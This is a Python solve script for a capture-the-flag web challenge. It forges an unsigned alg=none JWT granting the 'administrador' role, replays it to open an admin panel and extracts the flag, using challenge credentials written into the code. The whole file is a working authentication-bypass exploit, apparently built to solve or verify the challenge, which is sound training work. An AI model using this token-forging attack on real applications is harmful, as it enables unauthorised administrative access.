#!/usr/bin/env python3
"""Reto 2 — EduLab: Ascenso a administrador.

JWT alg=none bypass: the server decodes the token and trusts the `user_level`
claim without verifying any signature, and honours the attacker-supplied `alg`
header. Forging an unsigned token with user_level=administrador opens /admin.

Stdlib only. Exit 0 and prints the flag on success.
"""

import base64
import json
import re
import sys
import urllib.error
import urllib.request

BASE = "http://chals.tropicalhunters.com:9015"
USERNAME = "ana"
PASSWORD = "VPJPW5HAYuAUP8uf"
ROLE = "administrador"


def b64url(data):
    """Base64url-encode without padding, as JWT requires."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge_token():
    """Build an unsigned (alg=none) token granting the admin role."""
    header = b64url(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64url(
        json.dumps(
            {"sub": "1001", "username": USERNAME, "user_level": ROLE},
            separators=(",", ":"),
        ).encode()
    )
    return f"{header}.{payload}."


def fetch(path, token=None):
    """GET a path, optionally with the given edulab_token, returning the body."""
    headers = {}
    if token is not None:
        headers["Cookie"] = f"edulab_token={token}"
    req = urllib.request.Request(BASE + path, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.read().decode(errors="replace")
    except urllib.error.HTTPError as err:
        return err.read().decode(errors="replace")


def main():
    # Sanity check: the legit student token must be refused.
    login_req = urllib.request.Request(
        BASE + "/api/auth/login",
        data=json.dumps({"username": USERNAME, "password": PASSWORD}).encode(),
        headers={"Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(login_req, timeout=15) as resp:
            resp.read()
            set_cookie = resp.headers.get("Set-Cookie", "")
    except urllib.error.HTTPError as err:
        print(f"login failed: HTTP {err.code}", file=sys.stderr)
        return 1

    student_token = None
    for part in set_cookie.split(","):
        if "edulab_token=" in part:
            student_token = part.split("edulab_token=", 1)[1].split(";", 1)[0]
            break
    if not student_token:
        print("no edulab_token in login response", file=sys.stderr)
        return 1

    body = fetch("/admin", student_token)
    if "Acceso restringido" not in body:
        print("expected the student token to be rejected first", file=sys.stderr)
        return 1
    print("[+] student token correctly denied on /admin")

    # Forge and replay.
    token = forge_token()
    print(f"[+] forged alg=none token -> {token}")
    body = fetch("/admin", token)

    if "Acceso restringido" in body:
        print("forged token still rejected", file=sys.stderr)
        return 1

    flags = re.findall(r"TH\{[^}]+\}", body)
    if not flags:
        print("admin panel opened but no flag found", file=sys.stderr)
        return 1
    print("[+] admin panel opened")
    print(flags[0])
    return 0


if __name__ == "__main__":
    sys.exit(main())
